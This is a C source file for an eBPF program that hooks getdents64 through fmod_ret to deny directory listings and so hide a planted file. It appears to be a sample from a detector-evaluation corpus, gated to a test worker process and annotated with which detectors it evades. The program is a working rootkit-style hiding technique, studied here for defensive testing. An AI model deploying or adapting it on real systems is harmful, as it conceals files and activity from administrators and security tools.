/* hide-deny/dirents variant — hide entries by shortening the getdents return
 * via the fmod_ret program type (NO watched helper). Same goal as
 * getdents_reclen_merge (#36, caught). Evades. Loadable-corpus rewrite
 * (Task 8, docs/superpowers/specs/2026-11-28-loadable-corpus-design.md).
 *
 * Helper-id map (preserved EXACTLY):
 *   #14 bpf_get_current_pid_tgid  target (the original's void-cast call)
 *   #16 bpf_get_current_comm      [added by the rewrite] worker gate — the
 *        original returned 16 for EVERY getdents64 in the guest (every ls of
 *        the boot would break); a deed target must be the harness worker
 *        ONLY. Both unwatched: D2 stays missed, D3 still catches via the
 *        fmod_ret/ prog-type rule.
 * Section preserved EXACTLY: fmod_ret/__x64_sys_getdents64.
 * Program name preserved: dirents_fmod_ret.
 *
 * Deed (manifest isolated-vm/deed/manifests/hide-deny/dirents/dirents_fmod_ret.manifest.json):
 * setup creates /var/tmp/hidedir with decoys + plant-hidden.txt; `worker-list`
 * runs a python worker (comm "denywrk") that listdir(3)s it. This program's
 * return value becomes the worker's getdents64 result: -EPERM, the listing
 * fails and NO entry (the plant entry included) reaches the walker.
 * `verify-list-any` asserts the captured listing contains NO
 * plant-hidden.txt -> DEED_OK.
 *
 * REWRITE SUBSTITUTION (return value only; the D3 catch is the fmod_ret/
 * prog-type rule, not the constant): the original returned 16, a short
 * count "fewer bytes than one record". But the fmod_ret trampoline only
 * short-circuits on a NON-ZERO return, and it skips the call body — the
 * user buffer is never written, so a walker trusting a 16-byte count over
 * unwritten bytes has no exit condition (it parses uninitialized memory
 * forever). And a zero return is a NO-OP (the kernel calls the real
 * getdents64). Substituted -EPERM: the listing is denied outright — the
 * same whole-listing hide effect, verified cleanly.
 *
 * Attach note: manifest type "lsm" (the driver's no-fmod_ret workaround —
 * bpf_program__attach_lsm uses the program's own expected_attach_type =
 * BPF_MODIFY_RETURN from the fmod_ret/ section;
 * __x64_sys_getdents64 is error-injectable on 6.8.0-147-generic,
 * probe-verified).
 */
#include "vmlinux-local.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

char LICENSE[] SEC("license") = "GPL";

#define EPERM 1

static __always_inline int is_worker(void)
{
	char comm[16] = {};

	bpf_get_current_comm(&comm, sizeof(comm));            /* 16 — added worker gate */
	return comm[0]=='d' && comm[1]=='e' && comm[2]=='n' && comm[3]=='y' &&
	       comm[4]=='w' && comm[5]=='r' && comm[6]=='k' && comm[7]=='\0';
}

SEC("fmod_ret/__x64_sys_getdents64")
int BPF_KPROBE(dirents_fmod_ret, const struct pt_regs *regs)
{
	__u64 pid_tgid = bpf_get_current_pid_tgid();           /* 14 — target */
	int pid = pid_tgid >> 32;

	(void)pid;
	if (!is_worker())
		return 0;            /* other tasks: fmod_ret no-op (call through) */
	return -EPERM;           /* whole listing denied (incl. the plant entry) */
}